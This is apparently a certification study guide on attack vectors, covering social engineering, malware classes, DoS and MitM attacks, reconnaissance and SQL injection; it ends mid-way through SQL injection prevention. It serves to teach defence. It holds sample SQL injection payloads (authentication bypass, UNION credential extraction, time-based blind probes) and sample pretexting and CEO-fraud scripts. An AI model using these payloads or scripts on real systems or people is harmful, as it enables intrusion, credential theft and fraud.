# 🎯 Attack Vectors & Techniques

> **Domain 2.2 - Exam Weight: ~8%**  
> *Attack methods, social engineering, malware types, and network attacks*

---

## 🎯 Learning Objectives

- Analyze **Social Engineering** attacks and psychological manipulation
- Identify **Malware Types** and their characteristics
- Evaluate **Network-Based Attacks** and protocols exploitation
- Understand **Application Attacks** and code vulnerabilities
- Implement **Physical Attack** countermeasures

---

## 🧠 Social Engineering Attacks

**Definition:** The use of psychological manipulation to trick users into making security mistakes or giving away sensitive information by exploiting human psychology rather than technical vulnerabilities.

### **🎭 Social Engineering Psychology**

```
Human Psychological Triggers:

┌─────────────────────────────────────────────────────────────┐
│                 PSYCHOLOGICAL PRINCIPLES                    │
├─────────────────────────────────────────────────────────────┤
│ 🔥 URGENCY & SCARCITY                                      │
│ ├── "Act now or lose this opportunity"                      │
│ ├── "Limited time offer expires today"                     │
│ ├── "System will be locked in 5 minutes"                   │
│ └── "Only 2 licenses remaining"                            │
├─────────────────────────────────────────────────────────────┤
│ 👑 AUTHORITY & COMPLIANCE                                   │
│ ├── "Your CEO requested this immediately"                  │
│ ├── "IT Security requires your password"                   │
│ ├── "IRS demands immediate payment"                        │
│ └── "Police investigation needs cooperation"               │
├─────────────────────────────────────────────────────────────┤
│ 🤝 SOCIAL PROOF & TRUST                                    │
│ ├── "Everyone in accounting has done this"                 │
│ ├── "Your colleague recommended you"                       │
│ ├── "Microsoft verified security update"                   │
│ └── "Trusted by millions of users"                         │
├─────────────────────────────────────────────────────────────┤
│ 💔 FEAR & INTIMIDATION                                     │
│ ├── "Your account has been compromised"                    │
│ ├── "Legal action will be taken"                          │
│ ├── "System infected with virus"                          │
│ └── "Identity theft detected"                             │
├─────────────────────────────────────────────────────────────┤
│ 🎁 RECIPROCITY & HELPFULNESS                              │
│ ├── "Free gift for participating"                         │
│ ├── "Helping with important survey"                       │
│ ├── "Returning your lost wallet"                          │
│ └── "Fixing your computer problem"                         │
└─────────────────────────────────────────────────────────────┘

Success Factors:
• Emotional manipulation overrides logical thinking
• Time pressure prevents careful consideration
• Authority figures bypass normal skepticism
• Familiarity breeds trust and compliance
• Fear motivates immediate action
```

### **📧 Phishing Attacks**

**Definition:** Fraudulent attempts to obtain sensitive information by disguising as trustworthy entities in electronic communications.

#### **🎣 Phishing Attack Types**

```
Phishing Attack Taxonomy:

                    TARGET SPECIFICITY
                          │
                    BROAD │ NARROW
                     ┌────┼────┐
           VOLUME    │    │    │
            HIGH  ┌──┼────┼────┼──┐
                  │  │    │    │  │
                  │  │ PHISHING  │ │ SPEAR
                  │  │ (Mass)    ├─┤ PHISHING
                  │  │           │ │ (Targeted)
                  │  └───────────┘ │
            LOW   │                │
                  │ VISHING        │ WHALING
                  │ (Voice)        │ (Executives)
                  │                │
                  └────────────────┘

Attack Types Explained:

📧 PHISHING (Mass/Spray):
├── Sent to thousands of random targets
├── Generic messages and branding
├── Low success rate (0.1-3%)
├── Automated tools and botnets
└── Example: "Your PayPal account suspended"

🎯 SPEAR PHISHING (Targeted):
├── Researched individual targets
├── Personalized content and context
├── Higher success rate (10-40%)
├── Often precedes APT campaigns
└── Example: "John, the budget report you requested"

🐋 WHALING (Executive Targeting):
├── C-level and high-value targets
├── Business context and urgency
├── Sophisticated social engineering
├── High-value information theft
└── Example: "CEO, urgent acquisition details"

📞 VISHING (Voice Phishing):
├── Phone-based social engineering
├── Caller ID spoofing
├── Authority and urgency tactics
└── Example: "Bank security calling about fraud"

📱 SMISHING (SMS Phishing):
├── Text message-based attacks
├── Short URLs and app downloads
├── Urgency and fear tactics
└── Example: "Click to verify account"
```

#### **🔍 Phishing Email Analysis**

```
Phishing Email Indicators:

EMAIL HEADER ANALYSIS:
┌─────────────────────────────────────────────────────────────┐
│ From: security@paypaI.com (note the capital 'i')           │ ← Domain spoofing
│ Reply-To: noreply@suspicious-domain.ru                     │ ← Suspicious reply
│ Subject: URGENT: Your PayPal Account Suspended             │ ← Urgency tactic
│ Date: Tue, 15 Jan 2024 03:47:22 +0800                     │ ← Odd timestamp
└─────────────────────────────────────────────────────────────┘

CONTENT ANALYSIS:
┌─────────────────────────────────────────────────────────────┐
│ Dear Customer,                                              │ ← Generic greeting
│                                                             │
│ We detected suspicious activity on your account.           │ ← Fear induction
│ Click HERE to verify your identity immediately:            │ ← Urgency + action
│                                                             │
│ [Verify Account Now] ← Suspicious button/link              │
│                                                             │
│ If you don't verify within 24 hours, your account         │ ← Time pressure
│ will be permanently suspended.                              │
│                                                             │
│ Thank you,                                                  │
│ PayPal Security Team                                        │ ← Authority claim
└─────────────────────────────────────────────────────────────┘

TECHNICAL INDICATORS:
├── URL Analysis: paypal-security.suspicious.com/verify
├── Link Destination: Different from displayed text
├── Attachment Analysis: Suspicious file types (.exe, .scr)
├── Email Authentication: SPF/DKIM/DMARC failures
├── Metadata: Unusual sending patterns or routing
└── Language: Grammar errors, awkward phrasing

Red Flags Checklist:
☑️ Generic greetings ("Dear Customer")
☑️ Urgent action required
☑️ Suspicious sender domain
☑️ Mismatched URLs
☑️ Threats of account closure
☑️ Request for sensitive information
☑️ Grammar and spelling errors
☑️ Unusual file attachments
```

### **👥 Pretexting & Impersonation**

**Definition:** Creating fabricated scenarios to engage victims and gain their trust to obtain information or access that would not normally be given.

#### **🎭 Common Pretexting Scenarios**

```
Pretexting Scenarios by Impersonation:

IT SUPPORT IMPERSONATION:
┌─────────────────────────────────────────────────────────────┐
│ Script: "Hi, this is Mike from IT Security. We're seeing    │
│ suspicious login attempts on your account. I need to        │
│ verify your credentials to secure your account."            │
├─────────────────────────────────────────────────────────────┤
│ Goals:                                                      │
│ ├── Obtain login credentials                               │
│ ├── Install "security software" (malware)                  │
│ ├── Gain remote access to workstation                      │
│ └── Bypass security controls                               │
├─────────────────────────────────────────────────────────────┤
│ Success Factors:                                            │
│ ├── Authority (IT department)                              │
│ ├── Urgency (security threat)                              │
│ ├── Technical jargon (credibility)                         │
│ └── Problem-solving (helpful approach)                      │
└─────────────────────────────────────────────────────────────┘

VENDOR/CONTRACTOR IMPERSONATION:
┌─────────────────────────────────────────────────────────────┐
│ Script: "Hello, I'm calling from your managed security      │
│ provider. We need to perform emergency maintenance on       │
│ your firewall tonight. Can you provide VPN access?"        │
├─────────────────────────────────────────────────────────────┤
│ Goals:                                                      │
│ ├── Network access credentials                             │
│ ├── System configuration information                       │
│ ├── Physical facility access                               │
│ └── Business process knowledge                              │
└─────────────────────────────────────────────────────────────┘

EXECUTIVE IMPERSONATION:
┌─────────────────────────────────────────────────────────────┐
│ Email: "This is Sarah [CEO]. I'm in meetings all day but   │
│ need you to process an urgent wire transfer. Please send   │
│ $50,000 to this account for the acquisition. Thanks!"      │
├─────────────────────────────────────────────────────────────┤
│ Goals:                                                      │
│ ├── Financial fraud (wire transfers)                       │
│ ├── Sensitive business information                         │
│ ├── Access to confidential systems                         │
│ └── Authorization for policy changes                        │
└─────────────────────────────────────────────────────────────┘
```

### **🚪 Physical Social Engineering**

#### **🕴️ Tailgating & Piggybacking**

```
Physical Access Attack Methods:

TAILGATING (Unauthorized Following):
┌─────────────────────────────────────────────────────────────┐
│                     SECURE ENTRANCE                         │
│                          │                                 │
│     [Authorized User] ─────> [Badge Reader] ─────> ENTRY   │
│           │                     │                    │     │
│           ▼                     │                    │     │
│     [Attacker Follows]          │                    │     │
│           │                     │                    │     │
│           └─────────────────────┼────────────────────┘     │
│                                │                           │
│ Technique: Follow closely behind authorized person          │
│ Success Rate: 70-80% (social politeness)                   │
│ Countermeasures: Mantraps, security awareness training     │
└─────────────────────────────────────────────────────────────┘

PIGGYBACKING (Authorized Assistance):
┌─────────────────────────────────────────────────────────────┐
│ Scenario: "Can you help me? My hands are full with these   │
│ delivery boxes and I can't reach my badge."                │
├─────────────────────────────────────────────────────────────┤
│ Psychology:                                                 │
│ ├── Helpfulness (social obligation)                        │
│ ├── Plausible scenario (delivery person)                   │
│ ├── Physical props (boxes, uniform)                        │
│ └── Time pressure (holding heavy items)                     │
└─────────────────────────────────────────────────────────────┘

SHOULDER SURFING:
┌─────────────────────────────────────────────────────────────┐
│ Technique: Observing sensitive information over shoulder    │
│ Targets:                                                    │
│ ├── Password entry at workstations                         │
│ ├── PIN entry at ATMs or card readers                      │
│ ├── Sensitive documents on desks                           │
│ ├── Screen contents during presentations                    │
│ └── Mobile device usage in public                          │
├─────────────────────────────────────────────────────────────┤
│ Countermeasures:                                            │
│ ├── Privacy screens and filters                            │
│ ├── Clean desk policies                                    │
│ ├── Positioning awareness                                   │
│ └── Physical privacy barriers                               │
└─────────────────────────────────────────────────────────────┘
```

---

## 🦠 Malware Types & Characteristics

**Definition:** Malicious software designed to damage, disrupt, gain unauthorized access to, or otherwise negatively impact computer systems, networks, or devices.

### **🧬 Malware Classification**

```
Malware Taxonomy by Function:

                    PAYLOAD TYPE
                         │
                DESTRUCTIVE │ NON-DESTRUCTIVE
                     ┌──────┼──────┐
    SELF-    HIGH ┌──┼──────┼──────┼──┐
  REPLICATING    │  │      │      │  │
             ┌───┼──┴── WORMS ────┴──┼───┐
             │   │                  │   │
             │ VIRUSES          TROJANS │
        LOW  │                      │   │
             └─────────────────┬─────────┘
                              │
                         SPYWARE
                           │
                       ROOTKITS
                           │
                      RANSOMWARE

Primary Categories:
• VIRUS: Requires host file, spreads via execution
• WORM: Self-replicating, spreads via network
• TROJAN: Disguised malware, appears legitimate
• ROOTKIT: Hides presence, maintains persistence
• SPYWARE: Data collection and surveillance
• RANSOMWARE: Data encryption for extortion
• ADWARE: Unwanted advertising display
• POTENTIALLY UNWANTED PROGRAMS (PUPs)
```

### **🦠 Virus Types**

**Definition:** Malicious code that attaches itself to legitimate programs or files and spreads when the infected file is executed.

#### **🔬 Virus Classification**

```
Virus Types by Infection Method:

FILE INFECTORS:
┌─────────────────────────────────────────────────────────────┐
│ Target: Executable files (.exe, .com, .dll)                │
│ Method: Prepend, append, or cavity infection                │
│ Examples: Jerusalem, Cascade, Lehigh                        │
│                                                             │
│ Infection Process:                                          │
│ 1. Virus scans for uninfected executables                  │
│ 2. Modifies file to include viral code                     │
│ 3. Original program functionality preserved                 │
│ 4. Spreads when infected program runs                      │
└─────────────────────────────────────────────────────────────┘

BOOT SECTOR VIRUSES:
┌─────────────────────────────────────────────────────────────┐
│ Target: Master Boot Record (MBR) or boot sectors           │
│ Method: Overwrites boot code with viral code               │
│ Examples: Michelangelo, Stoned, Form                        │
│                                                             │
│ Infection Process:                                          │
│ 1. Virus infects boot sector of disk                       │
│ 2. Loads before operating system                           │
│ 3. Gains control of system during boot                     │
│ 4. Spreads to other disks and removable media              │
└─────────────────────────────────────────────────────────────┘

MACRO VIRUSES:
┌─────────────────────────────────────────────────────────────┐
│ Target: Document files with macro capabilities              │
│ Method: Embeds malicious macros in documents               │
│ Examples: Melissa, I LOVE YOU, Concept                     │
│                                                             │
│ Infection Vector:                                           │
│ 1. Email attachment or shared document                      │
│ 2. User opens infected document                            │
│ 3. Macros execute automatically or via social engineering  │
│ 4. Virus spreads to other documents                        │
└─────────────────────────────────────────────────────────────┘

POLYMORPHIC VIRUSES:
┌─────────────────────────────────────────────────────────────┐
│ Characteristic: Changes signature with each infection       │
│ Evasion: Avoids signature-based detection                  │
│ Examples: Satan Bug, Tremor, Tequila                       │
│                                                             │
│ Technical Details:                                          │
│ ├── Mutation Engine: Encrypts/decrypts payload             │
│ ├── Variable Encryption: Different keys each infection     │
│ ├── Code Morphing: Changes instruction sequences           │
│ └── Signature Variance: No consistent detection pattern    │
└─────────────────────────────────────────────────────────────┘
```

### **🐛 Worms**

**Definition:** Self-replicating malware that spreads across networks without requiring human interaction or host files.

#### **🌐 Worm Propagation Methods**

```
Network Worm Propagation:

EMAIL WORMS:
├── Mass mailing to address book contacts
├── Social engineering subject lines
├── Executable attachments or malicious links
└── Examples: ILOVEYOU, Mydoom, Sobig

NETWORK SHARE WORMS:
├── Exploits weak passwords or default accounts
├── Spreads via SMB/CIFS file sharing
├── Drops copies in shared folders
└── Examples: Conficker, Blaster

VULNERABILITY EXPLOITATION:
├── Scans for vulnerable services/applications
├── Uses known exploits for propagation
├── Examples: Code Red (IIS), SQL Slammer (SQL Server)
└── Morris Worm (UNIX services)

REMOVABLE MEDIA WORMS:
├── Spreads via USB drives, CDs, network shares
├── Uses Autorun.inf for automatic execution
├── Examples: Stuxnet, Conficker variants
└── Often combined with other attack vectors

Worm Lifecycle:
1. SCANNING: Find vulnerable targets
2. EXPLOITATION: Compromise target systems
3. REPLICATION: Copy worm code to new host
4. INSTALLATION: Establish persistence
5. PROPAGATION: Continue spreading process
6. PAYLOAD: Execute malicious functionality
```

### **🎭 Trojans & Remote Access Tools**

**Definition:** Malware disguised as legitimate software that provides unauthorized access to the infected system.

#### **🕵️ Trojan Categories**

```
Trojan Types by Functionality:

REMOTE ACCESS TROJANS (RATs):
┌─────────────────────────────────────────────────────────────┐
│ Purpose: Complete remote control of victim system          │
│ Capabilities:                                               │
│ ├── Screen capture and keylogging                          │
│ ├── File system access and manipulation                    │
│ ├── Camera and microphone activation                       │
│ ├── Password harvesting                                     │
│ └── Additional malware installation                         │
├─────────────────────────────────────────────────────────────┤
│ Examples: DarkComet, njRAT, Poison Ivy, Cobalt Strike      │
│ Detection: Network traffic analysis, behavioral monitoring  │
└─────────────────────────────────────────────────────────────┘

BANKING TROJANS:
┌─────────────────────────────────────────────────────────────┐
│ Purpose: Financial theft and fraud                          │
│ Techniques:                                                 │
│ ├── Man-in-the-Browser (MitB) attacks                      │
│ ├── Web injection and form grabbing                        │
│ ├── Screen overlays and fake login pages                   │
│ ├── Session hijacking and transaction manipulation         │
│ └── Mobile banking app compromise                           │
├─────────────────────────────────────────────────────────────┤
│ Examples: Zeus/Zbot, Emotet, TrickBot, Qakbot              │
│ Indicators: Unusual network traffic to banking sites       │
└─────────────────────────────────────────────────────────────┘

INFORMATION STEALERS:
┌─────────────────────────────────────────────────────────────┐
│ Purpose: Credential and data harvesting                     │
│ Data Targets:                                               │
│ ├── Browser saved passwords and cookies                    │
│ ├── Email client credentials                               │
│ ├── FTP and SSH client information                         │
│ ├── Cryptocurrency wallet data                             │
│ ├── System and network information                         │
│ └── Documents and file contents                             │
├─────────────────────────────────────────────────────────────┤
│ Examples: AZORult, RedLine, Vidar, Raccoon                 │
│ Exfiltration: HTTP POST, email, cloud storage, FTP        │
└─────────────────────────────────────────────────────────────┘

DOWNLOADERS/DROPPERS:
┌─────────────────────────────────────────────────────────────┐
│ Purpose: Initial infection vector for additional payloads   │
│ Functions:                                                  │
│ ├── Download and execute secondary malware                 │
│ ├── Environment checking and anti-analysis                 │
│ ├── Persistence mechanism establishment                     │
│ └── Communication with command and control                  │
├─────────────────────────────────────────────────────────────┤
│ Examples: Emotet (as dropper), IcedID, BazarLoader         │
│ Chain: Email → Dropper → Banking Trojan → RAT             │
└─────────────────────────────────────────────────────────────┘
```

### **👻 Rootkits**

**Definition:** Software designed to maintain persistent access to a computer while hiding its presence from the operating system and security software.

#### **🔍 Rootkit Types by Operating Level**

```
Rootkit Classification by System Level:

┌─────────────────────────────────────────────────────────────┐
│                    SYSTEM ARCHITECTURE                      │
├─────────────────────────────────────────────────────────────┤
│ USER APPLICATIONS                                           │ ← Application Rootkits
│ ├── Web browsers, office apps, games                       │   (Library injection)
│ └── User-level malware and trojans                         │
├─────────────────────────────────────────────────────────────┤
│ OPERATING SYSTEM KERNEL                                     │ ← Kernel Rootkits
│ ├── System calls, device drivers                           │   (SSDT hooking)
│ └── Memory management, process scheduling                   │   (DKOM attacks)
├─────────────────────────────────────────────────────────────┤
│ HYPERVISOR LAYER                                            │ ← Hypervisor Rootkits
│ ├── Virtual machine management                              │   (Blue Pill, SubVirt)
│ └── Hardware virtualization                                 │
├─────────────────────────────────────────────────────────────┤
│ FIRMWARE/BIOS                                               │ ← Firmware Rootkits
│ ├── UEFI/BIOS code                                         │   (LoJax, MosaicRegressor)
│ └── Hardware initialization                                 │
├─────────────────────────────────────────────────────────────┤
│ HARDWARE                                                    │ ← Hardware Rootkits
│ ├── CPU microcode, chipset firmware                        │   (Extremely rare)
│ └── Network card, storage controller                       │
└─────────────────────────────────────────────────────────────┘

Detection Difficulty: Hardware > Firmware > Hypervisor > Kernel > Application
Removal Difficulty: Hardware > Firmware > Hypervisor > Kernel > Application
```

#### **🛠️ Rootkit Techniques**

```
Rootkit Hiding Techniques:

PROCESS HIDING:
├── Direct Kernel Object Manipulation (DKOM)
├── System Service Descriptor Table (SSDT) hooking
├── Inline function hooking
└── Process list unlinking

FILE SYSTEM HIDING:
├── File system filter drivers
├── Master File Table (MFT) manipulation
├── Directory traversal interception
└── File attribute modification

NETWORK HIDING:
├── Winsock Layered Service Provider (LSP)
├── Network Driver Interface Specification (NDIS) filtering
├── TCP/IP stack manipulation
└── Port hiding and traffic redirection

REGISTRY HIDING:
├── Registry callback filtering
├── Key and value enumeration hooking
├── Registry virtualization
└── Configuration data obfuscation

ANTI-DETECTION TECHNIQUES:
├── VM and sandbox detection
├── Debugger detection and evasion
├── Security software identification
├── Code obfuscation and packing
└── Timing-based analysis evasion
```

### **🔐 Ransomware**

**Definition:** Malware that encrypts victims' files or locks systems and demands payment for restoration, combining extortion with sophisticated encryption.

#### **💰 Ransomware Evolution**

```
Ransomware Evolution Timeline:

1989: AIDS Trojan (First known ransomware)
├── Floppy disk distribution
├── Simple file hiding technique
└── $189 payment demand

2005-2012: Early Modern Ransomware
├── Fake antivirus scareware
├── System locker ransomware
└── Police/FBI impersonation

2013: CryptoLocker Revolution
├── Strong RSA-2048 encryption
├── Bitcoin payment demands
├── Sophisticated C&C infrastructure
└── $27M+ revenue generated

2017: WannaCry Global Outbreak
├── EternalBlue exploit (NSA leak)
├── 300,000+ infections worldwide
├── Critical infrastructure impact
└── Kill switch discovery

2019+: Double/Triple Extortion
├── Data encryption + exfiltration
├── Public leak threats
├── Customer/partner notification
└── DDoS attacks on victims

2023+: Ransomware-as-a-Service (RaaS)
├── Affiliate programs (70/30 splits)
├── Professional customer service
├── Encrypted chat support
└── Negotiation specialists
```

#### **🎯 Ransomware Attack Chain**

```
Modern Ransomware Attack Lifecycle:

1. INITIAL ACCESS
   ├── Phishing emails with malicious attachments
   ├── RDP brute force attacks
   ├── VPN vulnerabilities exploitation
   ├── Supply chain compromises
   └── Insider threats and credentials

2. RECONNAISSANCE & PERSISTENCE
   ├── Network discovery and mapping
   ├── Active Directory enumeration
   ├── Backup location identification
   ├── Security tool inventory
   └── Privilege escalation preparation

3. LATERAL MOVEMENT
   ├── Credential harvesting (Mimikatz)
   ├── Pass-the-hash attacks
   ├── Golden ticket attacks (Kerberos)
   ├── WMI and PowerShell abuse
   └── Administrative share access

4. DATA EXFILTRATION (Double Extortion)
   ├── Sensitive data identification
   ├── Data compression and staging
   ├── Encrypted communication channels
   ├── Cloud storage uploads
   └── Proof-of-data screenshots

5. IMPACT & ENCRYPTION
   ├── Backup deletion/corruption
   ├── Shadow copy removal
   ├── Security tool disabling
   ├── File encryption deployment
   └── Ransom note deployment

6. EXTORTION & NEGOTIATION
   ├── Payment demand delivery
   ├── Leak site publication threats
   ├── Customer notification threats
   ├── Negotiation via encrypted channels
   └── Payment processing (Bitcoin/Monero)

Timeline: Days to months (average: 4-6 weeks)
Success Rate: 40-60% payment rate
Average Payment: $200K-$2M (enterprise)
```

---

## 🌐 Network-Based Attacks

### **🔥 Denial of Service (DoS) Attacks**

**Definition:** Attacks designed to make a machine or network resource unavailable to its intended users by temporarily or indefinitely disrupting services.

#### **⚡ DoS Attack Types**

```
DoS Attack Classification:

VOLUMETRIC ATTACKS (Layer 3/4):
┌─────────────────────────────────────────────────────────────┐
│ Goal: Consume bandwidth or connection state tables          │
│                                                             │
│ UDP Flood:                                                  │
│ ├── Sends large volumes of UDP packets                     │
│ ├── Targets random ports on victim                         │
│ ├── Forces ICMP "port unreachable" responses               │
│ └── Amplification via DNS, NTP, memcached                  │
│                                                             │
│ ICMP Flood (Ping Flood):                                   │
│ ├── Overwhelms target with ICMP echo requests              │
│ ├── Consumes bandwidth and processing power                │
│ └── Often uses spoofed source addresses                    │
│                                                             │
│ SYN Flood:                                                  │
│ ├── Exploits TCP three-way handshake                       │
│ ├── Sends SYN packets without completing handshake        │
│ ├── Exhausts connection state table                        │
│ └── Prevents legitimate connections                         │
└─────────────────────────────────────────────────────────────┘

PROTOCOL ATTACKS (Layer 3/4):
┌─────────────────────────────────────────────────────────────┐
│ Goal: Exploit protocol weaknesses or consume resources      │
│                                                             │
│ Ping of Death:                                              │
│ ├── Oversized ICMP packets (>65,535 bytes)                │
│ ├── Causes buffer overflow or system crash                 │
│ └── Historical attack (mostly patched)                      │
│                                                             │
│ Smurf Attack:                                               │
│ ├── ICMP echo requests to broadcast addresses              │
│ ├── Spoofed source IP (victim's address)                   │
│ ├── All hosts respond to victim                            │
│ └── Amplification effect (1:many)                          │
│                                                             │
│ Fraggle Attack:                                             │
│ ├── Similar to Smurf but uses UDP                          │
│ ├── Targets UDP echo service (port 7)                      │
│ └── Broadcast amplification                                 │
└─────────────────────────────────────────────────────────────┘

APPLICATION LAYER ATTACKS (Layer 7):
┌─────────────────────────────────────────────────────────────┐
│ Goal: Exhaust application resources with legitimate requests │
│                                                             │
│ HTTP Flood:                                                 │
│ ├── High volume of HTTP GET/POST requests                  │
│ ├── Targets web server resources                           │
│ ├── Difficult to distinguish from legitimate traffic       │
│ └── Often uses botnets for distribution                    │
│                                                             │
│ Slowloris:                                                  │
│ ├── Partial HTTP requests                                  │
│ ├── Keeps connections open indefinitely                    │
│ ├── Exhausts connection pool                               │
│ └── Low bandwidth requirement                               │
│                                                             │
│ DNS Amplification:                                          │
│ ├── Small DNS queries, large responses                     │
│ ├── Spoofed source addresses                               │
│ ├── Open DNS resolvers as amplifiers                       │
│ └── Amplification factor: 28-54x                           │
└─────────────────────────────────────────────────────────────┘
```

#### **🌊 Distributed Denial of Service (DDoS)**

```
DDoS Attack Architecture:

                    ┌─────────────────┐
                    │    ATTACKER     │ ← Command & Control
                    │  (Bot Master)   │
                    └─────────────────┘
                           │
                           ▼
              ┌─────────────────────────────┐
              │     COMMAND & CONTROL      │
              │        NETWORK             │
              └─────────────────────────────┘
                           │
        ┌──────────────────┼──────────────────┐
        │                  │                  │
        ▼                  ▼                  ▼
┌─────────────┐    ┌─────────────┐    ┌─────────────┐
│   BOT/ZOMBIE│    │   BOT/ZOMBIE│    │   BOT/ZOMBIE│
│   (Handler) │    │   (Handler) │    │   (Handler) │
└─────────────┘    └─────────────┘    └─────────────┘
        │                  │                  │
    ┌───┼───┐          ┌───┼───┐          ┌───┼───┐
    │   │   │          │   │   │          │   │   │
    ▼   ▼   ▼          ▼   ▼   ▼          ▼   ▼   ▼
   Bot Bot Bot        Bot Bot Bot        Bot Bot Bot
  (100s)             (100s)             (100s)
                              │
                              ▼
                    ┌─────────────────┐
                    │     TARGET      │ ← Victim System
                    │     SYSTEM      │
                    └─────────────────┘

Botnet Sizes:
• Small: 100-1,000 bots
• Medium: 1,000-10,000 bots  
• Large: 10,000-100,000 bots
• Massive: 100,000+ bots (Mirai: 600,000+)

Attack Volume:
• Traditional: 1-10 Gbps
• Large-scale: 10-100 Gbps
• Massive: 100+ Gbps (Record: 2.3 Tbps in 2020)
```

### **🎯 Man-in-the-Middle (MitM) Attacks**

**Definition:** Attacks where the attacker secretly intercepts and potentially alters communications between two parties who believe they are communicating directly with each other.

#### **🕴️ MitM Attack Types**

```
Man-in-the-Middle Attack Methods:

ARP POISONING/SPOOFING:
┌─────────────────────────────────────────────────────────────┐
│ Network: 192.168.1.0/24                                    │
│                                                             │
│ Victim (192.168.1.10) ←────────────→ Router (192.168.1.1) │
│          │                                      ▲           │
│          │                                      │           │
│          ▼                                      │           │
│ Attacker (192.168.1.50) ─ Sends fake ARP ──────┘           │
│                            replies claiming                 │
│                            to be the router                 │
│                                                             │
│ Attack Process:                                             │
│ 1. Attacker sends ARP reply: "192.168.1.1 is at MAC-ATK"  │
│ 2. Victim updates ARP table with attacker's MAC            │
│ 3. Victim sends traffic to attacker instead of router      │
│ 4. Attacker forwards traffic (optional) to avoid detection │
└─────────────────────────────────────────────────────────────┘

DNS SPOOFING:
┌─────────────────────────────────────────────────────────────┐
│ Attack Goal: Redirect victim to malicious websites         │
│                                                             │
│ Methods:                                                    │
│ ├── DNS Cache Poisoning                                    │
│ │   ├── Corrupt DNS resolver's cache                       │
│ │   ├── Insert malicious IP mappings                       │
│ │   └── Affects all users of that resolver                 │
│ │                                                          │
│ ├── DNS Hijacking                                          │
│ │   ├── Compromise DNS server configuration                │
│ │   ├── Modify zone files                                  │
│ │   └── Redirect entire domains                            │
│ │                                                          │
│ └── Local DNS Modification                                 │
│     ├── Modify victim's hosts file                         │
│     ├── Change DNS server settings                         │
│     └── Use rogue DNS server                               │
└─────────────────────────────────────────────────────────────┘

SSL/TLS INTERCEPTION:
┌─────────────────────────────────────────────────────────────┐
│ SSL Strip Attack:                                           │
│ 1. Victim connects to HTTP site                            │
│ 2. Site redirects to HTTPS                                 │
│ 3. Attacker intercepts and serves fake HTTP version        │
│ 4. Maintains HTTP connection with victim                   │
│ 5. Creates HTTPS connection to real server                 │
│                                                             │
│ SSL Downgrade Attack:                                       │
│ 1. Intercept SSL/TLS handshake                             │
│ 2. Modify cipher suite negotiation                         │
│ 3. Force weak encryption or no encryption                  │
│ 4. Decrypt or modify traffic                               │
│                                                             │
│ Rogue Certificate Attack:                                   │
│ 1. Present fraudulent SSL certificate                      │
│ 2. Social engineer user to accept certificate              │
│ 3. Establish encrypted connection with attacker            │
│ 4. Decrypt and potentially modify traffic                  │
└─────────────────────────────────────────────────────────────┘
```

### **🔍 Network Reconnaissance**

#### **🗺️ Network Scanning & Enumeration**

```
Network Reconnaissance Phases:

PASSIVE RECONNAISSANCE:
┌─────────────────────────────────────────────────────────────┐
│ Goal: Gather information without direct target interaction  │
│                                                             │
│ OSINT (Open Source Intelligence):                           │
│ ├── DNS lookup and zone transfers                          │
│ ├── WHOIS database queries                                 │
│ ├── Search engine reconnaissance                           │
│ ├── Social media intelligence gathering                    │
│ ├── Job posting analysis                                   │
│ └── Financial and regulatory filings                       │
│                                                             │
│ Network Traffic Analysis:                                   │
│ ├── Passive network monitoring                             │
│ ├── Wireless network scanning                              │
│ ├── Metadata extraction                                    │
│ └── Timing and pattern analysis                            │
└─────────────────────────────────────────────────────────────┘

ACTIVE RECONNAISSANCE:
┌─────────────────────────────────────────────────────────────┐
│ Goal: Directly probe target systems for information        │
│                                                             │
│ Network Scanning:                                           │
│ ├── Ping sweeps (ICMP echo requests)                       │
│ ├── Port scanning (TCP/UDP)                                │
│ ├── Network topology mapping                               │
│ └── Route tracing and path discovery                       │
│                                                             │
│ Service Enumeration:                                        │
│ ├── Banner grabbing                                        │
│ ├── Service version detection                              │
│ ├── Protocol-specific probes                               │
│ └── Application fingerprinting                             │
│                                                             │
│ Vulnerability Scanning:                                     │
│ ├── Automated vulnerability assessment                     │
│ ├── Configuration weakness detection                       │
│ ├── Patch level identification                             │
│ └── Security control bypass attempts                       │
└─────────────────────────────────────────────────────────────┘

Port Scanning Techniques:
┌─────────────────┬─────────────────┬─────────────────┐
│    TECHNIQUE    │   DESCRIPTION   │   DETECTION     │
├─────────────────┼─────────────────┼─────────────────┤
│ TCP Connect     │ Full handshake  │ Easy to detect  │
│ TCP SYN         │ Half-open scan  │ Moderate        │
│ TCP FIN         │ Stealth scan    │ Hard to detect  │
│ TCP NULL        │ No flags set    │ Hard to detect  │
│ TCP Xmas        │ All flags set   │ Hard to detect  │
│ UDP Scan        │ UDP probe       │ Slow, noisy     │
│ Idle Scan       │ Zombie host     │ Very stealthy   │
└─────────────────┴─────────────────┴─────────────────┘
```

---

## 💻 Application-Based Attacks

### **💉 Injection Attacks**

#### **🗃️ SQL Injection**

**Definition:** Code injection technique that exploits security vulnerabilities in database-driven applications by inserting malicious SQL statements into entry fields.

```
SQL Injection Attack Types:

CLASSIC SQL INJECTION:
┌─────────────────────────────────────────────────────────────┐
│ Vulnerable Query:                                           │
│ SELECT * FROM users WHERE username='$user' AND pass='$pwd' │
│                                                             │
│ Malicious Input:                                            │
│ Username: admin'--                                          │
│ Password: anything                                          │
│                                                             │
│ Resulting Query:                                            │
│ SELECT * FROM users WHERE username='admin'-- AND pass='...'│
│                                                             │
│ Result: Authentication bypass (comment ignores password)    │
└─────────────────────────────────────────────────────────────┘

UNION-BASED SQL INJECTION:
┌─────────────────────────────────────────────────────────────┐
│ Vulnerable Query:                                           │
│ SELECT name, price FROM products WHERE id='$id'            │
│                                                             │
│ Malicious Input:                                            │
│ id = 1' UNION SELECT username,password FROM users--        │
│                                                             │
│ Resulting Query:                                            │
│ SELECT name,price FROM products WHERE id='1'               │
│ UNION SELECT username,password FROM users--'               │
│                                                             │
│ Result: Extracts usernames and passwords from users table  │
└─────────────────────────────────────────────────────────────┘

BLIND SQL INJECTION:
┌─────────────────────────────────────────────────────────────┐
│ Scenario: Application doesn't display error messages       │
│                                                             │
│ Boolean-based Blind:                                        │
│ ├── Test: id=1' AND 1=1--  (True condition)               │
│ ├── Test: id=1' AND 1=2--  (False condition)              │
│ ├── Compare responses to infer data                        │
│ └── Extract data bit by bit                                │
│                                                             │
│ Time-based Blind:                                           │
│ ├── Test: id=1'; WAITFOR DELAY '00:00:05'--               │
│ ├── Measure response time                                  │
│ ├── Use conditional delays to extract data                 │
│ └── Example: IF (ASCII(SUBSTRING(user,1,1))>65) DELAY     │
└─────────────────────────────────────────────────────────────┘

SQL Injection Prevention:
┌─────────────────────────────────────────────────────────────┐
│ PARAMETERIZED QUERIES (Prepared Statements):                │
│ ├── Separate SQL logic from data                           │
